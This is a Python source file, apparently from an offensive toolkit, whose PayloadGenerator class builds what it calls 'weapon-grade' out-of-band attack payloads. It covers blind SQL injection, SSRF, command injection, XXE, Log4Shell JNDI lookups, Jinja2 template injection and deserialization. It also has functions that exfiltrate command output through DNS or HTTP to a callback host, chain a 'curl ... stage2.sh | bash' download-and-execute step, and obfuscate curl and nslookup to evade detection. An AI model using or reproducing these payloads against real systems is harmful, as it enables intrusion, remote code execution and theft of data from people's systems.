"""
OOB Payloads - Weapon-grade payload generation.
"""
from typing import Optional, Dict
from .types import OOBProtocol, VulnCategory

class PayloadGenerator:
    """
    Generates weapon-grade OOB payloads.
    """
    
    @staticmethod
    def get_payload_template(vuln_category: VulnCategory, protocol: OOBProtocol) -> str:
        """
        Get payload template for vulnerability + protocol combination.
        """
        templates = {
            # ==================== BLIND SQLI ====================
            (VulnCategory.BLIND_SQLI, OOBProtocol.DNS): 
                "'; SELECT LOAD_FILE(CONCAT('\\\\\\\\','{CALLBACK_URL}','\\\\a'))-- ",
            
            (VulnCategory.BLIND_SQLI, OOBProtocol.HTTP):
                "'; SELECT * FROM mysql.user WHERE '1'='1' AND LOAD_FILE('http://{CALLBACK_URL}')-- ",
            
            # ==================== BLIND SSRF ====================
            (VulnCategory.BLIND_SSRF, OOBProtocol.HTTP):
                "http://{CALLBACK_URL}",
            
            (VulnCategory.BLIND_SSRF, OOBProtocol.DNS):
                "http://{CALLBACK_URL}",  # Some parsers resolve DNS
            
            # ==================== BLIND RCE ====================
            (VulnCategory.BLIND_RCE, OOBProtocol.DNS):
                "; nslookup {CALLBACK_URL}",
            
            (VulnCategory.BLIND_RCE, OOBProtocol.HTTP):
                "; curl http://{CALLBACK_URL}/shell",
            
            (VulnCategory.BLIND_RCE, OOBProtocol.ICMP):
                "; ping -c 3 {CALLBACK_URL}",
            
            # ==================== BLIND XXE ====================
            (VulnCategory.BLIND_XXE, OOBProtocol.HTTP):
                '''<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://{CALLBACK_URL}/xxe">]>
<foo>&xxe;</foo>''',
            
            (VulnCategory.BLIND_XXE, OOBProtocol.FTP):
                '''<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "ftp://{CALLBACK_URL}/xxe.dtd">%xxe;]>
<foo>test</foo>''',
            
            # ==================== LOG4SHELL ====================
            (VulnCategory.LOG4SHELL, OOBProtocol.LDAP):
                "${jndi:ldap://{CALLBACK_URL}/Exploit}",
            
            (VulnCategory.LOG4SHELL, OOBProtocol.DNS):
                "${jndi:dns://{CALLBACK_URL}}",
            
            # ==================== BLIND TEMPLATE INJECTION ====================
            (VulnCategory.BLIND_TEMPLATE, OOBProtocol.HTTP):
                "{{''.__class__.__mro__[1].__subclasses__()[396]('curl http://{CALLBACK_URL}',shell=True,stdout=-1).communicate()}}",
            
            # ==================== DESERIALIZATION ====================
            (VulnCategory.DESERIALIZATION, OOBProtocol.DNS):
                "bash -c 'nslookup {CALLBACK_URL}'",  # In serialized object
        }
        
        key = (vuln_category, protocol)
        return templates.get(key, f"{{{{CALLBACK_URL}}}}")  # Fallback

    @staticmethod
    def add_exfiltration(payload: str, exfiltrate_cmd: str, protocol: OOBProtocol) -> str:
        """Add data exfiltration to payload."""
        if protocol == OOBProtocol.DNS:
            if "nslookup" in payload:
                payload = payload.replace(
                    "nslookup {CALLBACK_URL}",
                    f"nslookup `{exfiltrate_cmd}`.{{CALLBACK_URL}}"
                )
        
        elif protocol in [OOBProtocol.HTTP, OOBProtocol.HTTPS]:
            if "curl" in payload:
                payload = payload.replace(
                    "/callback",
                    f"/$({exfiltrate_cmd})"
                )
        
        return payload

    @staticmethod
    def make_multi_stage(payload: str, protocol: OOBProtocol) -> str:
        """Convert to multi-stage payload."""
        if protocol in [OOBProtocol.HTTP, OOBProtocol.HTTPS]:
            payload += " && curl http://{CALLBACK_URL}/stage2.sh | bash"
        return payload

    @staticmethod
    def apply_stealth(payload: str, vuln_category: VulnCategory) -> str:
        """Apply stealth techniques to payload."""
        if "curl" in payload:
            payload = payload.replace("curl", "$(echo Y3VybA== | base64 -d)")
        
        if "nslookup" in payload:
            payload = payload.replace("nslookup", "\\x6e\\x73\\x6c\\x6f\\x6f\\x6b\\x75\\x70")
        
        return payload

    @classmethod
    def build_payload(
        cls,
        protocol: OOBProtocol,
        vuln_category: VulnCategory,
        callback_url: str,
        payload_id: str,
        exfiltrate_data: Optional[str] = None,
        multi_stage: bool = False,
        stealth_mode: bool = False
    ) -> str:
        """Build the actual payload string."""
        payload_template = cls.get_payload_template(vuln_category, protocol)
        
        # Inject callback URL
        payload = payload_template.replace("{CALLBACK_URL}", callback_url)
        payload = payload.replace("{PAYLOAD_ID}", payload_id)
        
        if exfiltrate_data:
            payload = cls.add_exfiltration(payload, exfiltrate_data, protocol)
        
        if multi_stage:
            payload = cls.make_multi_stage(payload, protocol)
        
        if stealth_mode:
            payload = cls.apply_stealth(payload, vuln_category)
        
        return payload
